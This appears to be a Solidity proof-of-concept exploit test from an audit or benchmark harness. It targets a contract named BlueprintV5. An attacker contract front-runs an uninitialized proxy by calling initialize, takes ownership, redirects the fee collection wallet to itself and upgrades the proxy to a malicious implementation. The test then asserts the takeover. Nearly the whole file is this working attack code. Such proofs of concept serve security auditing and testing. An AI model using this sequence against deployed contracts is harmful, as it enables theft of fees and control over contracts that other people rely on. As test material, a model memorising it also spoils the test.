// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousImpl_9009_L07b1_r2 {}

contract Attacker_9009_L07b1_r2 {
    constructor(address blueprint, address maliciousImpl) {
        BlueprintV5(blueprint).initialize();
        BlueprintV5(blueprint).setFeeCollectionWalletAddress(address(this));
        BlueprintV5(blueprint).upgradeToAndCall(maliciousImpl, "");
    }
}

contract Exploit_9009_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address maliciousImpl = address(new MaliciousImpl_9009_L07b1_r2());
        uint256 nonce = vm.getNonce(address(this));
        address expectedAttacker = vm.computeCreateAddress(address(this), nonce);
        _attacker(expectedAttacker);

        Attacker_9009_L07b1_r2 attacker = new Attacker_9009_L07b1_r2(address(blueprint), maliciousImpl);
        assertEq(blueprint.owner(), address(attacker), "attacker not owner");
    }
}
